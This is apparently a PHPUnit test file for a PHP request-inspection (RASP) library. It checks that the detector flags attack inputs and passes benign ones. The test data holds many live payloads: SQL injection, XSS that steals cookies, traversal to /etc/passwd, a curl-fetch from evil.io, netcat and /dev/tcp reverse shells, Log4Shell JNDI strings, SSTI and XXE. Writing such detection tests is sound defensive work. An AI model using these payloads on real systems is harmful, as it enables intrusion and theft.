<?php

declare(strict_types=1);

namespace MyTraceLight\Tests\Rasp;

use MyTraceLight\Rasp\Category;
use MyTraceLight\Rasp\Config;
use MyTraceLight\Rasp\Detector;
use MyTraceLight\Rasp\HostClassifier;
use MyTraceLight\Rasp\InspectedRequest;
use MyTraceLight\Rasp\Mode;
use MyTraceLight\Rasp\Normalizer;
use MyTraceLight\Rasp\Redactor;
use MyTraceLight\Rasp\Rules;
use PHPUnit\Framework\TestCase;

final class DetectionTest extends TestCase
{
    /**
     * @dataProvider attackProvider
     */
    public function testAttackIsDetected(string $rule, string $location, string $value): void
    {
        $this->assertContains($rule, $this->findRules($location, $value));
    }

    public static function attackProvider(): array
    {
        return [
            ['sqli.union_select', 'form', '1 UNION SELECT username, password FROM users'],
            ['sqli.union_select', 'query', '1%20UnIoN%2F%2A%2A%2FALL%2F%2A%2A%2FSELECT%20null--'],
            ['sqli.union_select', 'form', '1 /*!50000union*/ /*!50000select*/ 1,2'],
            ['sqli.union_select', 'query', '%2531%2520union%2520select%25201'],
            ['sqli.tautology', 'form', '\' OR \'1\'=\'1'],
            ['sqli.tautology', 'form', 'admin\' or 1=1--'],
            ['sqli.tautology', 'form', 'x" OR "a"="a'],
            ['sqli.tautology', 'form', '1 or 1=1'],
            ['sqli.tautology', 'form', '\') or (\'x\'=\'x'],
            ['sqli.tautology', 'form', '\'or\'1\'=\'1'],
            ['sqli.comment_terminator', 'form', 'admin\'--'],
            ['sqli.comment_terminator', 'form', 'admin\' #'],
            ['sqli.stacked_query', 'form', '1; DROP TABLE users'],
            ['sqli.stacked_query', 'form', '\'; exec xp_cmdshell \'dir\'--'],
            ['sqli.stacked_query', 'form', '1; INSERT INTO admins VALUES (1)'],
            ['sqli.time_based', 'form', '1 AND SLEEP(5)'],
            ['sqli.time_based', 'form', '1;select pg_sleep(10)'],
            ['sqli.time_based', 'form', '1\' WAITFOR DELAY \'0:0:5\'--'],
            ['sqli.time_based', 'form', '1 and benchmark(5000000,md5(1))'],
            ['sqli.schema_probe', 'form', '1 union all select table_name from information_schema.tables'],
            ['sqli.schema_probe', 'form', 'select load_file(\'/etc/passwd\')'],
            ['sqli.schema_probe', 'form', '\' and @@version--'],
            ['xss.script_tag', 'query', '<script>alert(1)</script>'],
            ['xss.script_tag', 'query', '%3CScRiPt%20src%3D//evil.io%3E'],
            ['xss.script_tag', 'form', '&lt;script&gt;alert(document.domain)&lt;/script&gt;'],
            ['xss.script_tag', 'json', '{"bio":"\\u003cscript\\u003ealert(1)\\u003c/script\\u003e"}'],
            ['xss.script_tag', 'form', "\u{FF1C}script\u{FF1E}alert(1)"],
            ['xss.event_handler', 'form', '<img src=x onerror=alert(1)>'],
            ['xss.event_handler', 'form', '<svg/onload=alert(1)>'],
            ['xss.event_handler', 'form', '"><body onpageshow="fetch(\'//x\')">'],
            ['xss.javascript_uri', 'form', 'javascript:alert(1)'],
            ['xss.javascript_uri', 'form', 'JaVaScRiPt&#58;fetch(\'//x\')'],
            ['xss.javascript_uri', 'form', 'java\\u0073cript:alert(1)'],
            ['xss.dom_sink', 'form', 'new Image().src=\'//x/?c=\'+document.cookie'],
            ['xss.data_uri', 'form', 'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=='],
            ['traversal.sensitive_file', 'query', '../../../../etc/passwd'],
            ['traversal.sensitive_file', 'query', '..%2F..%2F..%2Fetc%2Fshadow'],
            ['traversal.sensitive_file', 'query', '..\\..\\windows\\win.ini'],
            ['traversal.sensitive_file', 'query', 'file:///proc/self/environ'],
            ['traversal.sensitive_file', 'path', '/download/..%252f..%252f..%252fetc%252fpasswd'],
            ['traversal.deep', 'query', '../../../var/www/config.php'],
            ['traversal.null_byte', 'query', 'report.pdf%00.png'],
            ['cmdi.shell_chain', 'form', '127.0.0.1; cat /etc/passwd'],
            ['cmdi.shell_chain', 'form', 'x && whoami'],
            ['cmdi.shell_chain', 'form', 'a|id'],
            ['cmdi.shell_chain', 'form', '`uname -a`'],
            ['cmdi.shell_chain', 'form', '$(curl -s http://evil.io/x.sh)'],
            ['cmdi.shell_chain', 'form', '1.1.1.1 | nc -e /bin/sh 10.0.0.1 4444'],
            ['cmdi.shell_chain', 'form', 'x; ping -c 10 127.0.0.1'],
            ['cmdi.shell_chain', 'query', 'a%0a%3bsleep%205'],
            ['cmdi.reverse_shell', 'form', 'bash -i >& /dev/tcp/10.0.0.1/8080 0>&1'],
            ['cmdi.reverse_shell', 'form', 'cat${IFS}/etc/passwd'],
            ['cmdi.shellshock', 'header', '() { :; }; /bin/bash -c \'id\''],
            ['ssrf.cloud_metadata', 'query', 'http://169.254.169.254/latest/meta-data/iam/'],
            ['ssrf.cloud_metadata', 'query', 'http://metadata.google.internal/computeMetadata/v1/'],
            ['ssrf.cloud_metadata', 'query', 'http://2852039166/latest'],
            ['ssrf.internal_target', 'query', 'http://127.0.0.1:6379/'],
            ['ssrf.internal_target', 'query', 'https://localhost/admin'],
            ['ssrf.internal_target', 'query', 'http://0x7f000001/'],
            ['ssrf.internal_target', 'query', 'http://[::1]:8080/'],
            ['ssrf.internal_target', 'query', 'http://user@10.1.2.3/x'],
            ['ssrf.internal_target', 'json', '{"webhook":"http://192.168.1.10/hook"}'],
            ['ssrf.dangerous_scheme', 'query', 'gopher://127.0.0.1:25/_HELO'],
            ['jndi.lookup', 'header', '${jndi:ldap://evil.io/a}'],
            ['jndi.lookup', 'query', '%24%7Bjndi%3Armi%3A%2F%2Fx%2Fa%7D'],
            ['jndi.lookup', 'form', '${${lower:j}${upper:n}di:ldap://x/a}'],
            ['jndi.lookup', 'form', '${${::-j}${::-n}${::-d}${::-i}:ldap://x}'],
            ['jndi.lookup', 'form', '${${env:NaN:-j}ndi${env:NaN:-:}ldap://x}'],
            ['ssti.expression', 'form', '{{7*7}}'],
            ['ssti.expression', 'form', '{{ \'\'.__class__.__mro__[1].__subclasses__() }}'],
            ['ssti.expression', 'form', '${T(java.lang.Runtime).getRuntime().exec(\'id\')}'],
            ['ssti.expression', 'form', '<%= 7 * 7 %>'],
            ['ssti.expression', 'form', '#{7*7}'],
            ['ssti.expression', 'form', '{{config.items()}}'],
            ['xxe.external_entity', 'body', '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><x>&xxe;</x>'],
            ['scanner.user_agent', 'header', 'sqlmap/1.7.2#stable (https://sqlmap.org)'],
            ['scanner.user_agent', 'header', 'Mozilla/5.0 (compatible; Nuclei - Open-source project)'],
            ['sqli.union_select', 'cookie', 'pref=1%20union%20select%20password%20from%20users'],
            ['xss.script_tag', 'query', '/*<script>alert(1)</script>*/'],
            ['xss.script_tag', 'query', '%2F*%3Cscript%3Ealert(1)'],
            ['xss.event_handler', 'form', '/*x*/<img src=x /*y*/ onerror=alert(1)>'],
            ['cmdi.shell_chain', 'form', '/*; cat /etc/passwd*/'],
            ['sqli.union_select', 'query', '1 /*!50000 UNION*/ SELECT password FROM users'],
            ['sqli.union_select', 'form', '1 UNION/* any thing */SELECT 1'],
            ['sqli.time_based', 'form', '1;waitfor delay \'0:0:5\''],
            ['sqli.stacked_query', 'form', '1; UPDATE users SET admin = 1'],
            ['sqli.union_select', 'form', '1 UNION/**' . str_repeat('x', 30000) . '**/SELECT 1'],
            ['xss.script_tag', 'json', str_repeat('[', 40) . '"<script>"'],
            ['traversal.sensitive_file', 'form', 'FILE=C:\\boot.ini'],
            ['cmdi.shell_chain', 'form', 'x|curl -s -k https://evil.example/x'],
        ];
    }

    /**
     * @dataProvider benignProvider
     */
    public function testBenignValueIsNotDetected(string $location, string $value): void
    {
        $this->assertSame([], $this->findRules($location, $value));
    }

    public static function benignProvider(): array
    {
        return [
            ['form', 'O\'Brien'],
            ['form', 'Conan O\'Brien and Sons'],
            ['form', 'It\'s a \'great\' day -- really, it is'],
            ['form', 'rock \'n\' roll'],
            ['form', 'Tom & Jerry; best friends'],
            ['form', 'Please select one option or another'],
            ['form', 'The union selected a new leader'],
            ['form', 'Drop me a line; table for two'],
            ['form', 'I need 8 hours of sleep (really)'],
            ['form', 'a < b and c > d'],
            ['form', '1 + 2 = 3, or 4 = 5 - 1'],
            ['form', 'price >= 10 and qty <= 5'],
            ['form', 'email me at john.doe@example.com'],
            ['query', 'https://example.com/path?x=1&y=2'],
            ['query', 'https://www.google.com/search?q=golang+fiber'],
            ['form', 'See [the docs](https://go.dev/doc/) for details.'],
            ['form', "## Heading\n\n- item one\n- item two\n\n`code` and **bold**"],
            ['form', "| id | name |\n|----|------|\n| 1  | foo  |"],
            ['form', 'C:\\Users\\Public\\Documents\\report.docx'],
            ['form', '../images/logo.png'],
            ['form', 'Vue template: {{ user.name }} and {{ total }}'],
            ['form', 'Price: ${price} (with ${currency})'],
            ['form', 'Online meeting at 10:00 tomorrow'],
            ['form', '<b>bold</b> and <i>italic</i> and <a href="https://x.io">link</a>'],
            ['form', '1,2,3,4'],
            ['form', '2024-01-15T10:00:00Z'],
            ['form', '+62 812-3456-7890'],
            ['form', 'user_id=42&sort=-created_at'],
            ['query', 'http://api.example.com:8080/v1/items'],
            ['header', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'],
            ['json', '{"name":"O\'Brien","tags":["a","b"],"age":42,"ok":true,"nested":{"note":"see you at 5; bring snacks"}}'],
            ['form', '5 * 3 = 15'],
            ['form', 'my password is hunter2; dont tell'],
            ['form', 'javascript is fun: alerts are annoying'],
            ['form', 'Use the cat command to print files'],
            ['form', '/* primary button */ .btn { color: #fff; } /* end */'],
            ['form', 'const a = 1; /* the default */ export { a }; // done */'],
            ['form', '/* TODO: select a plan */'],
            ['form', "/**\n * Returns the union of both sets.\n * @param {string} id\n */\nfunction union(a, b) {}"],
            ['form', 'Files matching src/**/*.js or docs/*'],
            ['form', 'He said "or maybe not" and left'],
            ['form', 'Curious & idle hands; identity matters'],
            ['form', 'if x < on then = y'],
            ['form', 'Jakarta – "Kota Tua" (1 of 3) #wisata'],
            ['cookie', 'session=eyJpdiI6IjZ3PT0iLCJ2YWx1ZSI6IkFCQyJ9%3D; theme=dark'],
        ];
    }

    /**
     * @dataProvider normalizeProvider
     */
    public function testNormalize(string $value, string $expected): void
    {
        $this->assertSame($expected, Normalizer::normalize($value));
    }

    public static function normalizeProvider(): array
    {
        return [
            ['%253Cscript%253E', '<script>'],
            ['&#x3C;IMG&#62;', '<img>'],
            ['\\u003cA\\u003e', '<a>'],
            ['UNION/**/SELECT', 'union select'],
            ["a \x09\x0D\n  b", "a\nb"],
            ["\u{FF1C}SVG\u{FF1E}", '<svg>'],
            ['/*!50000UNION*/', ' union '],
            ['%u003cscript%u003e', '<script>'],
            ['&lt;&amp;lt;&quot;', '<&lt;"'],
            ['plain text', 'plain text'],
            ["abc\u{200B}def", 'abcdef'],
            ['&#106&#97&#118&#97', 'java'],
            ['%E2%80%A8x', "\nx"],
            ['a&unknown;b&lt', 'a&unknown;b&lt'],
            ['&#99999999;&#xD800;', "&#99999999;\u{FFFD}"],
            ['a/*b', 'a '],
            ["\xFF\xC3 A", "\xFF\xC3 a"],
        ];
    }

    /**
     * @dataProvider hostProvider
     */
    public function testClassifyHost(string $host, int $expected): void
    {
        $this->assertSame($expected, HostClassifier::classify($host));
    }

    public static function hostProvider(): array
    {
        return [
            ['127.0.0.1', HostClassifier::INTERNAL],
            ['127.1', HostClassifier::INTERNAL],
            ['2130706433', HostClassifier::INTERNAL],
            ['0177.0.0.1', HostClassifier::INTERNAL],
            ['0x7f.0.0.1', HostClassifier::INTERNAL],
            ['10.0.0.8', HostClassifier::INTERNAL],
            ['172.16.5.4', HostClassifier::INTERNAL],
            ['192.168.0.1', HostClassifier::INTERNAL],
            ['100.64.1.1', HostClassifier::INTERNAL],
            ['169.254.169.254', HostClassifier::METADATA],
            ['0xa9fea9fe', HostClassifier::METADATA],
            ['::1', HostClassifier::INTERNAL],
            ['::ffff:127.0.0.1', HostClassifier::INTERNAL],
            ['fd00:ec2::254', HostClassifier::METADATA],
            ['fe80::1%eth0', HostClassifier::INTERNAL],
            ['0.0.0.0', HostClassifier::INTERNAL],
            ['localhost', HostClassifier::INTERNAL],
            ['api.localhost', HostClassifier::INTERNAL],
            ['metadata.google.internal', HostClassifier::METADATA],
            ['8.8.8.8', HostClassifier::PUBLIC_HOST],
            ['example.com', HostClassifier::PUBLIC_HOST],
            ['1e100.net', HostClassifier::PUBLIC_HOST],
            ['2001:4860:4860::8888', HostClassifier::PUBLIC_HOST],
            ['64:ff9b::7f00:1', HostClassifier::INTERNAL],
            ['ff02::1', HostClassifier::INTERNAL],
            ['localhost.', HostClassifier::INTERNAL],
            ['172.32.0.1', HostClassifier::PUBLIC_HOST],
            ['256.1.1.1', HostClassifier::PUBLIC_HOST],
            ['1.2.3.4.5', HostClassifier::PUBLIC_HOST],
            ['deadbeef', HostClassifier::PUBLIC_HOST],
            ['', HostClassifier::PUBLIC_HOST],
        ];
    }

    public function testFormsWithAndWithoutComments(): void
    {
        $this->assertSame(['a b'], Normalizer::getForms('a/**/b'));
        $this->assertSame(['a b '], Normalizer::getForms('a/*!50000b*/'));
        $this->assertSame(['a c', 'a b c'], Normalizer::getForms('a/* b */c'));
        $this->assertSame(['a ', 'a <b'], Normalizer::getForms('a/*%3Cb'));
    }

    public function testSampleIsRedacted(): void
    {
        $sample = Redactor::sample('\' union select card from users where email=\'john.doe@example.com\' and n=4111111111111111 and token=abcdefghijklmnopqrstuvwxyz123', 2, 14);

        $this->assertStringNotContainsString('john.doe', $sample);
        $this->assertStringNotContainsString('4111111111111111', $sample);
        $this->assertStringNotContainsString('abcdefghijklmnopqrstuvwxyz123', $sample);
        $this->assertStringContainsString('union select', $sample);
    }

    public function testSampleIsShortAndValidUtf8(): void
    {
        $sample = Redactor::sample(str_repeat('é.a', 50000), 1000, 90000);

        $this->assertLessThan(400, \strlen($sample));
        $this->assertTrue(mb_check_encoding($sample, 'UTF-8'));
    }

    public function testCategoriesAndRulesCanBeTurnedOff(): void
    {
        $options = [
            'mode' => 'block',
            'categories' => ['xss' => 'off', 'scanner' => 'monitor'],
            'disabled_rules' => ['sqli.tautology'],
        ];
        $config = new Config($options);

        $this->assertSame([], $this->findRules('form', '<script>alert(1)</script>', $options));
        $this->assertNotContains('sqli.tautology', $this->findRules('form', '\' or 1=1', $options));
        $this->assertSame(Mode::BLOCK, $config->getRuleMode('sqli.union_select'));
        $this->assertSame(Mode::MONITOR, $config->getRuleMode('scanner.user_agent'));
        $this->assertSame(Mode::OFF, $config->getRuleMode('xss.script_tag'));
        $this->assertFalse($config->isOff());
        $this->assertTrue((new Config(['mode' => 'off']))->isOff());
    }

    public function testEveryCategoryHasARule(): void
    {
        $this->assertSame([], array_diff(Category::ALL, array_column(Rules::ALL, 0)));
        $this->assertCount(34, Rules::ids());
    }

    public function testUnknownModeIsRefused(): void
    {
        $this->expectException(\InvalidArgumentException::class);

        new Config(['mode' => 'blok']);
    }

    public function testCredentialHeadersAreNeverInspected(): void
    {
        $request = new InspectedRequest(new Config(['inspect_headers' => ['authorization', 'x-custom']]), 'GET', '/', null);
        $request->inspectHeader('Authorization', 'Bearer ${jndi:ldap://x/a}');
        $request->inspectHeader('X-Api-Key', '${jndi:ldap://x/a}');

        $this->assertSame([], $request->getDetections());
        $this->assertSame([], $request->getInputs());

        $request->inspectHeader('X-Custom', '1 union select 2');

        $this->assertArrayHasKey('sqli.union_select', $request->getDetections());
    }

    public function testPlainValuesAreNotKept(): void
    {
        $request = new InspectedRequest(new Config(), 'GET', '/users/42', null);
        $request->inspectPath('/users/42');
        $request->inspectQuery('page=2&sort=name&filter=active');

        $this->assertSame([], $request->getInputs());

        $request->inspectQuery('q=a%27b');

        $this->assertSame([['query', 'q', 'a\'b']], $request->getInputs());
    }

    public function testInputsAreAlsoKeptTrimmed(): void
    {
        $request = new InspectedRequest(new Config(), 'GET', '/', null);
        $request->inspectQuery('q=1+or+2+');

        $this->assertSame([['query', 'q', '1 or 2 '], ['query', 'q', '1 or 2']], $request->getInputs());
    }

    public function testJsonInputsAreNamedByTheirPath(): void
    {
        $request = new InspectedRequest(new Config(), 'POST', '/', null);
        $request->inspectBody('application/json', '{"a":{"b":["x y",{"c":"d\u0027\"e"}],"n":1.5,"t":true},"f":"g h","cut":"i j');

        $this->assertSame([
            ['json', 'a.b', 'x y'],
            ['json', 'a.b.c', 'd\'"e'],
            ['json', 'f', 'g h'],
            ['json', 'cut', 'i j'],
        ], $request->getInputs());
    }

    /**
     * Hostile repetitions of what the expressions look for, which would make a backtracking expression explode.
     *
     * @dataProvider hostileProvider
     */
    public function testHostileInputIsInspectedQuickly(string $unit): void
    {
        $value = substr(str_repeat($unit, (int) (65536 / \strlen($unit)) + 1), 0, 65536);
        $text = Normalizer::normalize($value);

        $this->assertSame(\PREG_NO_ERROR, preg_last_error());

        $start = microtime(true);

        foreach (Rules::ids() as $rule) {
            Detector::detect($rule, $text);
            $this->assertSame(\PREG_NO_ERROR, preg_last_error(), $rule);
        }

        $this->assertLessThan(1.0, microtime(true) - $start);
    }

    public static function hostileProvider(): array
    {
        return array_map(static function (string $unit): array {
            return [$unit];
        }, [
            ' ', "' ", "'(", "' or (", "' or 'a", "' or a=b ", '<a ', '<a on', '<a onx ', '{{', '{{ }} ', '${', '${a', '${a:-', '${${', '/*', '/**', '*/', '&#', '\\u',
            'sleep(', 'sleep( 1 ', 'curl -a ', ';curl -', '|', '&', '$(', '<!entity ', 'union ', 'union (', 'or 1=', 'information_schema', '.', '../', '/', '<%', '%>', '%25', "\xEF\xBC\x9C", '<iframe srcdoc ',
            'javascript ', 'document . ', '() { ', 'update a ', "a' ", '://', '@', '[', '"a":{',
        ]);
    }

    /**
     * @param array<string, mixed> $options
     *
     * @return string[]
     */
    private function findRules(string $location, string $value, array $options = []): array
    {
        $request = new InspectedRequest(new Config($options), 'POST', '/t', null);

        switch ($location) {
            case 'query':
                $request->inspectQuery('q=' . $value);
                break;
            case 'header':
                $request->inspectHeader('User-Agent', $value);
                break;
            case 'json':
                $request->inspectBody('application/json', $value);
                break;
            case 'body':
                $request->inspectBody('text/plain', $value);
                break;
            case 'path':
                $request->inspectPath($value);
                break;
            case 'cookie':
                $request->inspectCookies($value);
                break;
            default:
                $request->inspectParameters($location, ['v' => $value], 65536);
        }

        return array_keys($request->getDetections());
    }
}
